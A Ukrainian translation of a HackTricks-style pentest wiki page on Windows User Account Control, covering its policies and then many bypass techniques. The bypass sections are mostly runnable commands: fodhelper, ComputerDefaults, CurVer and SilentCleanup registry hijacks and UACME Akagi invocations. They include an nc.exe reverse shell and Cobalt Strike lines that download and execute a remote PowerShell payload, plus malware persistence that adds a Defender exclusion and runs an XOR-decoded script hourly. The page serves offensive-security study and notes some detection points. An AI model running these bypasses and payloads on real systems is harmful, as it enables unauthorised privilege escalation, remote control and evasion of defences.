# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — контроль облікових записів користувачів

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Контроль облікових записів користувачів (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) — це функція, яка забезпечує **запит на підтвердження для дій із підвищеними правами**. Програми мають різні рівні `integrity`, і програма з **високим рівнем** може виконувати завдання, які **потенційно можуть поставити систему під загрозу**. Якщо UAC увімкнено, програми й завдання завжди **виконуються в контексті безпеки облікового запису без прав адміністратора** , якщо адміністратор явно не надасть цим програмам або завданням доступ до системи на рівні адміністратора. Це зручна функція, яка захищає адміністраторів від ненавмисних змін, але не вважається межею безпеки.<sup>[[2]](#references)</sup>

Докладніше про рівні цілісності:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Коли використовується UAC, користувач-адміністратор отримує два маркери: маркер стандартного користувача для виконання звичайних дій із середнім рівнем цілісності та маркер із правами адміністратора.

На [цій сторінці](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) докладно описано роботу UAC, зокрема процес входу в систему, взаємодію з користувачем, і архітектуру UAC.<sup>[[2]](#references)</sup> Адміністратори можуть використовувати політики безпеки, щоб налаштувати роботу UAC відповідно до потреб своєї організації на локальному рівні (за допомогою secpol.msc), або налаштувати параметри й розгорнути їх за допомогою об’єктів групової політики (GPO) у доменному середовищі Active Directory. Різні параметри докладно описано [тут](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Для UAC можна налаштувати 10 параметрів групової політики. У таблиці нижче наведено додаткові відомості:

| Параметр групової політики                                                                                                                                                                                                                                                                                                                                                           | Розділ реєстру                | Параметр за замовчуванням                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Контроль облікових записів користувачів: режим схвалення адміністратором для вбудованого облікового запису адміністратора](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Вимкнено)                                             |
| [Контроль облікових записів користувачів: поведінка запиту на підвищення прав для адміністраторів у режимі схвалення адміністратором](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Запитувати підтвердження для файлів, відмінних від файлів Windows, на захищеному робочому столі) |
| [Контроль облікових записів користувачів: поведінка запиту на підвищення прав для стандартних користувачів](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Запитувати облікові дані на захищеному робочому столі)         |
| [Контроль облікових записів користувачів: виявляти інсталяції програм і запитувати підвищення прав](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Увімкнено; за замовчуванням вимкнено у випуску Enterprise)           |
| [Контроль облікових записів користувачів: підвищувати рівень виконуваних файлів лише за умови їх підписання та перевірки](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Вимкнено)                                             |
| [Контроль облікових записів користувачів: підвищувати рівень програм UIAccess, лише якщо їх інстальовано в захищених розташуваннях](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Увімкнено)                                              |
| [Контроль облікових записів користувачів: запускати всіх адміністраторів у режимі схвалення адміністратором](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Увімкнено)                                              |
| [Контроль облікових записів користувачів: дозволити програмам UIAccess запитувати підвищення рівня без використання захищеного робочого столу](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Вимкнено)                                             |
| [Контроль облікових записів користувачів: переходити до захищеного робочого столу під час запиту на підвищення рівня](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Увімкнено)                                              |
| [Контроль облікових записів користувачів: перенаправляти помилки запису у файли та реєстр до розташувань користувача](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Увімкнено)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Політики інсталяції програмного забезпечення у Windows

За замовчуванням **локальні політики безпеки** (у більшості систем — «secpol.msc») налаштовано так, щоб **забороняти користувачам без прав адміністратора встановлювати програмне забезпечення**. Це означає, що навіть якщо такий користувач зможе завантажити інсталятор вашої програми, він не зможе запустити його без облікового запису адміністратора.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Ключі реєстру для примусового запиту UAC на підвищення рівня

Якщо ви — звичайний користувач без прав адміністратора, можна налаштувати так, щоб UAC **запитував облікові дані облікового запису «standard»** , коли той намагається виконати певні дії. Для цього потрібно змінити певні **ключі реєстру**, на що потрібні права адміністратора, якщо тільки не існує способу **обійти UAC** або зловмисник уже не ввійшов у систему як адміністратор.

Навіть якщо користувач входить до групи **Адміністратори** , ці зміни змушують його **повторно вводити облікові дані свого облікового запису** для виконання адміністративних дій.

**На практиці це корисно лише тоді, коли у вас уже є токен із підвищеними правами, спосіб обходу UAC або неправильна конфігурація, що дозволяє змінити ці ключі; інакше запис до реєстру буде заблоковано.**

Ось ключі та параметри реєстру, які потрібно змінити (значення за замовчуванням наведено в дужках):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Це також можна зробити вручну за допомогою засобу «Локальна політика безпеки». Після внесення змін для виконання адміністративних операцій користувачеві буде запропоновано повторно ввести облікові дані.

### <span class="translation-source-anchor" id="note"></span>Примітка

**Контроль облікових записів користувачів не є межею безпеки.** Тому звичайні користувачі не можуть вийти за межі своїх облікових записів і отримати права адміністратора без експлойту для локального підвищення привілеїв.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Попросити користувача надати «повний доступ до комп’ютера»

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Привілеї UAC

- Захищений режим Internet Explorer використовує перевірки рівня цілісності, щоб не дозволити процесам із високим рівнем цілісності (наприклад, веббраузерам) отримувати доступ до даних із низьким рівнем цілісності (наприклад, до папки тимчасових файлів Internet). Для цього браузер запускається з маркером низького рівня цілісності. Коли браузер намагається отримати доступ до даних, збережених у зоні з низьким рівнем цілісності, операційна система перевіряє рівень цілісності процесу й відповідно надає доступ. Ця функція допомагає запобігти атакам із віддаленим виконанням коду, які намагаються отримати доступ до конфіденційних даних у системі.
- Коли користувач входить до Windows, система створює маркер доступу, що містить список привілеїв користувача. Привілеї визначаються як сукупність прав і можливостей користувача. Маркер також містить список облікових даних користувача, які використовуються для автентифікації користувача на комп’ютері та доступу до мережевих ресурсів.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Автоматичний вхід адміністратора

Щоб налаштувати автоматичний вхід до Windows певного користувача під час запуску, задайте **розділ реєстру `AutoAdminLogon`**. Це зручно для кіоск-систем або тестування. Використовуйте цей параметр лише в захищених системах, оскільки пароль зберігатиметься у відкритому вигляді в реєстрі.

Задайте такі ключі за допомогою редактора реєстру або команди `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = ім’я користувача
  - `DefaultPassword` = пароль

Щоб повернути звичайний режим входу, установіть для `AutoAdminLogon` значення 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Обхід UAC

> [!TIP]
> Зауважте: якщо у вас є графічний доступ до комп’ютера жертви, обійти UAC просто — достатньо натиснути «Так», коли з’явиться запит UAC

Обхід UAC потрібен у такій ситуації: **UAC увімкнено, ваш процес працює в контексті із середнім рівнем цілісності, а ваш користувач належить до групи адміністраторів**.

Важливо зазначити, що **обійти UAC набагато складніше, якщо встановлено найвищий рівень безпеки (Always), ніж за будь-якого іншого рівня (Default).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Швидке первинне оцінювання з оболонки із середнім рівнем цілісності

Перш ніж намагатися обійти захист, переконайтеся, що ви маєте справу з відповідним сценарієм, і зіставте збірку системи з відомими робочими методами:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Практичні примітки:
- Якщо `EnableLUA=0`, обхід не потрібен: будь-який маркер адміністратора може безпосередньо запросити високий рівень цілісності.
- `ConsentPromptBehaviorAdmin=2` або `5` — типовий сценарій для автоматичного підвищення прав або обходів на основі COM.
- Параметр `Always Notify` ускладнює обхід, але все одно перевірте конкретну збірку, а не припускайте, що обхід не спрацює: UACME і далі відстежує деякі методи, `AlwaysNotify compatible`, у сучасних збірках Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC вимкнено

Якщо UAC уже вимкнено (`ConsentPromptBehaviorAdmin` має значення **`0`**), можна **запустити зворотну оболонку з правами адміністратора** (високий рівень цілісності), наприклад:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Обхід UAC за допомогою дублювання токена

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Локальний RPC + об’єкт налагодження для повторного використання

Локальний інтерфейс RPC AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` може створити процес із увімкненим налагодженням. Процеси, створені для налагодження в одному потоці, спільно використовують об’єкт налагодження цього потоку; подія створення передає дескриптор процесу з повним доступом, навіть якщо результат RPC сам по собі надає лише обмежений доступ. Завдяки цьому повторне використання об’єкта налагодження стає засобом обходу UAC для користувача із середнім рівнем цілісності, що входить до групи Administrators.<sup>[[11]](#references)[[12]](#references)</sup>

Практичний ланцюжок дій:<sup>[[11]](#references)[[12]](#references)</sup>

1. Викличте метод локального RPC (безпосередньо або через `NdrAsyncClientCall`), щоб створити непідвищений допоміжний процес із увімкненим налагодженням.
2. Отримайте значення `ProcessDebugObjectHandle` за допомогою `NtQueryInformationProcess`, від’єднайте його через `NtRemoveProcessDebug`, збережіть об’єкт і завершіть допоміжний процес.
3. Використайте той самий інтерфейс RPC, щоб створити довірений процес з автоматичним підвищенням прав, а потім зв’яжіть збережений об’єкт із потоком виклику за допомогою `DbgUiSetThreadDebugObject`.
4. Викличте `WaitForDebugEvent` і отримайте дескриптор процесу з події `CREATE_PROCESS_DEBUG_EVENT`; продублюйте його за допомогою `NtDuplicateObject`, перш ніж продовжити.
5. Передайте продубльований дескриптор у `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` і запустіть корисне навантаження зі структурою розширених параметрів запуску. Це дає змогу повторно використати контекст підвищеного процесу й надати дочірньому процесу зв’язок із батьківським, що виглядає довіреним.

Шукайте коротку послідовність дій, а не лише виконуваний файл з автоматичним підвищенням прав: створення процесу через локальний RPC AppInfo, запити до `ProcessDebugObjectHandle`, від’єднання/повторне приєднання налагоджувача, негайна подія створення процесу для налагодження, дублювання дескриптора, а також дочірній процес, у якого записаний батьківський процес не збігається з процесом, що викликав API створення.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Дуже** простий «обхід» UAC (повний доступ до файлової системи)

Якщо у вас є оболонка користувача, який входить до групи Administrators, ви можете **підключити спільний ресурс C$** через SMB (файлову систему) як локальний новий диск і отримати **доступ до всього в файловій системі** (навіть до домашньої теки Administrator).

> [!WARNING]
> **Схоже, цей спосіб більше не працює**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Обхід UAC за допомогою Cobalt Strike

Методи Cobalt Strike працюватимуть лише за умови, що для UAC не встановлено максимальний рівень безпеки

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

У **Empire** та **Metasploit** також є кілька модулів для **обходу** **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Підвищені інтерфейси COM (`ICMLuaUtil` / `CMSTPLUA`)

Об’єкти COM з автоматичним підвищенням прав залишаються практичним вектором атаки через UAC у сучасних збірках. UACME і надалі позначає `ICMLuaUtil` як робочий у поточних гілках Windows, а інструменти для атак і далі адаптують `CMSTPLUA`, поєднуючи інтерактивний процес робочого стола, виконання 64-розрядного коду, а іноді й маскування PEB/процесу перед викликом COM Elevation Moniker.<sup>[[3]](#references)</sup>

Практичні поради:
- Віддавайте перевагу **64-бітному** процесу в **інтерактивному сеансі** користувача (зазвичай це `explorer.exe` або його дочірній процес).
- Якщо звичайна оболонка не спрацьовує, повторіть спробу за допомогою реалізації BOF / UACME, а не простого засобу-обгортки для `CreateProcess`.
- Очікуйте, що дочірній процес запуститься в **окремому процесі з підвищеними правами**; багато BOF не підвищують права поточного beacon на місці.

### <span class="translation-source-anchor" id="krbuacbypass"></span>Обхід KRBUAC

Документація та інструмент у [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Експлойти для обходу UAC

[**UACME**](https://github.com/hfiref0x/UACME) — це набір методів обходу UAC. Скомпілюйте його за допомогою Visual Studio або MSBuild; під час збирання створюється кілька виконуваних файлів (наприклад, `Source\Akagi\output\x64\Debug\Akagi.exe`), тому виберіть метод, відповідний збірці цільової системи.<sup>[[3]](#references)</sup>\
Будьте обережні: деякі способи обходу запускають видимі програми або показують запити, які можуть привернути увагу користувача.<sup>[[3]](#references)</sup>

У UACME зазначено **збірку, починаючи з якої запрацював кожен метод**.<sup>[[3]](#references)</sup> Ви можете знайти метод, що впливає на потрібні вам версії:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Також на цій [сторінці](https://en.wikipedia.org/wiki/Windows_10_version_history) можна визначити випуск Windows за номером збірки `1607`.

На практиці спершу варто **визначити збірку системи**, а вже потім застосовувати відповідний метод:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` швидко порівнює локальну збірку з відомими методами обходу UAC, що допомагає швидко відсіяти неробочі PoC.<sup>[[4]](#references)</sup>
- `UACME` залишається найкращим загальнодоступним каталогом для зіставлення методу обходу з конкретною збіркою. У версії 3.7.1 додано методи 83–85, а в попередньому випуску наявні методи повторно перевірено на **Windows 11 25H2**; перевірте таблицю методів і примітки до випуску, а не вважайте, що старий PoC досі працює без змін.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Ланцюжки WNF/UIAccess, сумісні з Always Notify (UACME 3.7.1)

`Always Notify` не усуває всі способи обходу UAC. У UACME 3.7.1 реалізовано три нові методи для x64, які поєднують контрольований користувачем стан середовища/протоколу з поведінкою підвищеної запланованої задачі або UIAccess; усі вони позначені як `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** перенаправте `SystemRoot`, щоб процес, запущений через WNF, `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` змусив підвищений `taskhostw.exe` завантажити сторонній `unifiedconsent.dll`. У UACME відстежується, починаючи зі збірки Windows 10 19041.
- **84 — TabTip:** застосуйте той самий примітив зі змінною середовища до UIAccess `TabTip.exe`, який залежно від збірки завантажує `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` або `rsaenh.dll`, а потім перейдіть із отриманого контексту UIAccess із високим рівнем цілісності. У UACME відстежується, починаючи з Windows 8.1 / Server 2016.
- **85 — Narrator:** перехопіть протокол `feedback-hub` для поточного користувача, керуйте Narrator за допомогою `Alt+CapsLock+F`, а потім запустіть доступну для запису копію `osk.exe`, яка завантажить сторонній `OskSupport.dll`. Для цього потрібен інтерактивний робочий стіл; у UACME метод відстежується, починаючи з Windows 10 1809 / Server 2019.

Після збирання модулів корисного навантаження й Akagi відповідно до документації UACME запустіть відповідний метод за номером (необов’язкова команда за замовчуванням — `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Методи 84 і 85 залежать від UIAccess та взаємодії з робочим столом, тому не очікуйте, що вони працюватимуть без змін у Session 0 або в оболонці неінтерактивної служби. Усі три методи змінюють стан середовища/протоколу та розміщують DLL; перевірте реалізацію й видаліть ці артефакти після тестування.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Перевизначення завантажувача WebView2 у Quick Assist (Завжди сповіщати)

У класичному режимі UAC підписаний UIAccess-файл `QuickAssist.exe` може запускатися без запиту на підтвердження, навіть за параметра **Завжди сповіщати**. Його завантажувач WebView2 приймає перевизначення `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` для поточного користувача зі значенням-рядком `QuickAssist.exe`, що вказує на вибрану папку. Якщо ця папка містить DLL зловмисника за шляхом `EBWebView\x64\EmbeddedBrowserWebView.dll` (або `x86` для 32-розрядної збірки), DLL завантажується в процес UIAccess із високим рівнем цілісності. Це **ще не маркер адміністратора**: щоб отримати права адміністратора, перейдіть до наявного процесу з високим рівнем цілісності, вікно якого відкрито на тому самому робочому столі, або запустіть доступне підвищене завдання, яке його створить, використовуючи [процес із перехопленням вікна UIAccess і дескриптором процесу](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Оригінальний PoC містить DLL WebView2 і ресурс версії, записує тимчасове перевизначення, запускає `ms-quick-assist:`, а потім видаляє свої артефакти. Зберіть PoC і його зразок DLL, а потім перевірте їх в інтерактивному сеансі клієнта з установленими Quick Assist і WebView2; метод **81** у UACME — ще одна реалізація. Не вважайте, що це працюватиме в актуальних збірках із функцією **Захист адміністратора** : Microsoft змінила запуск UIAccess, щоб використовувати відфільтрований маркер тіньового адміністратора, усунувши передумову спільного профілю користувача для цього перевизначення завантажувача.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Обхід UAC — fodhelper.exe (перехоплення реєстру)

Довірений двійковий файл `fodhelper.exe` автоматично отримує підвищені привілеї в сучасних версіях Windows. Під час запуску він звертається до наведеного нижче шляху реєстру для поточного користувача, не перевіряючи дієслово `DelegateExecute`. Додавання туди команди дає змогу процесу з рівнем цілісності Medium (користувач входить до групи Administrators) запустити процес із рівнем цілісності High без запиту UAC.

Шлях реєстру, до якого звертається fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Дії в PowerShell (задайте корисне навантаження, а потім запустіть)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Працює, якщо поточний користувач входить до групи Administrators, а рівень UAC — типовий/помірний (не «Завжди сповіщати» з додатковими обмеженнями).
- Використовуйте шлях `sysnative`, щоб запустити 64-бітну версію PowerShell із 32-бітного процесу в 64-бітній Windows.
- Корисним навантаженням може бути будь-яка команда (PowerShell, cmd або шлях до EXE-файлу). Для непомітності не використовуйте інтерфейси, що показують запити.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Запуск `ComputerDefaults.exe` для того самого обробника `ms-settings`

`ComputerDefaults.exe` використовує те саме зіставлення `ms-settings\Shell\Open\command` для поточного користувача, що й `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Після встановлення команди за замовчуванням і порожнього значення `DelegateExecute`, як описано вище, використайте `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` як альтернативний спосіб запуску; не повторюйте налаштування реєстру.<sup>[[13]](#references)[[14]](#references)</sup> Передумови щодо адміністратора з рівнем цілісності Medium і політики UAC, наведені вище в примітках до `fodhelper.exe`, також застосовуються.<sup>[[2]](#references)[[3]](#references)</sup> UACME описує цей спосіб запуску починаючи з Windows 10 RS4 (збірка 17134), тож перевірте його на цільовій збірці.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Варіант із перехопленням CurVer/розширення (лише HKCU)

У нещодавніх зразках, що зловживають `fodhelper.exe`, не використовують `DelegateExecute`, а натомість **перенаправляють ProgID `ms-settings`** за допомогою значення `CurVer` для поточного користувача. Двійковий файл, як і раніше, автоматично отримує підвищені привілеї та шукає обробник у `HKCU`, тож для додавання ключів права адміністратора не потрібні:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Отримавши підвищені привілеї, зловмисне програмне забезпечення зазвичай **вимикає майбутні запити** , встановлюючи `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` у значення `0`, а потім вдається до додаткових методів обходу захисту (наприклад, `Add-MpPreference -ExclusionPath C:\ProgramData`) і відтворює механізм закріплення, щоб виконуватися з високим рівнем цілісності. Типове завдання для закріплення зберігає на диску **зашифрований XOR скрипт PowerShell** і щогодини декодує та виконує його в пам’яті:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

У цьому варіанті також видаляється дропер і залишаються лише підготовлені корисні навантаження, тож виявлення залежить від моніторингу **перехоплення `CurVer`**, втручання в `ConsentPromptBehaviorAdmin`, створення виключень Defender або запланованих завдань, які розшифровують PowerShell у пам’яті.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Обхід UAC через завдання `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` запускає `cleanmgr.exe` з найвищими привілеями та розгортає змінну `%windir%` із середовища користувача. Якщо ви контролюєте `HKCU\Environment\windir`, можна перенаправити це розгортання на довільну команду й отримати високий рівень цілісності без діалогового вікна підтвердження.<sup>[[8]](#references)</sup> Цей метод усе ще варто тестувати на новіших збірках, оскільки UACME досі підтримує цю техніку, а останні відомості про помилки свідчать, що у Windows 11 24H2 може знадобитися лише незначно змінити розстановку лапок.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Якщо в цій збірці завдання бере шлях у лапки, спробуйте ще раз, додавши лапку в кінці корисного навантаження (наприклад, `cmd.exe"`). Після тестування завжди видаляйте `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Інші способи обходу UAC

Багато класичних способів обходу UAC, які зловживають потоками інтерфейсу, об’єктами COM або взаємодією з робочим столом, потребують **повноцінного інтерактивного сеансу** жертви; звичайної оболонки `nc.exe` або служби, що працює в **сеансі 0** , часто недостатньо.

Часто це можна вирішити за допомогою сеансу **meterpreter** . Перейдіть до **процесу** , у якого значення **сеансу** дорівнює **1**:

![Спрямуйте ms-settings на спеціальне розширення (.thm) і зв’яжіть це розширення з нашим корисним навантаженням — інший спосіб обходу UAC: це можна зробити за допомогою сеансу meterpreter. Перейдіть до процесу, у якого значення Session...](<../../images/image (863).png>)

(_explorer.exe_ має підійти)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Обхід UAC через графічний інтерфейс

Якщо у вас є доступ до **графічного інтерфейсу, ви можете просто підтвердити запит UAC** , коли він з’явиться; технічний обхід насправді не потрібен. Тому для практичного подолання перешкод, створених UAC, часто достатньо отримати сеанс із графічним інтерфейсом.

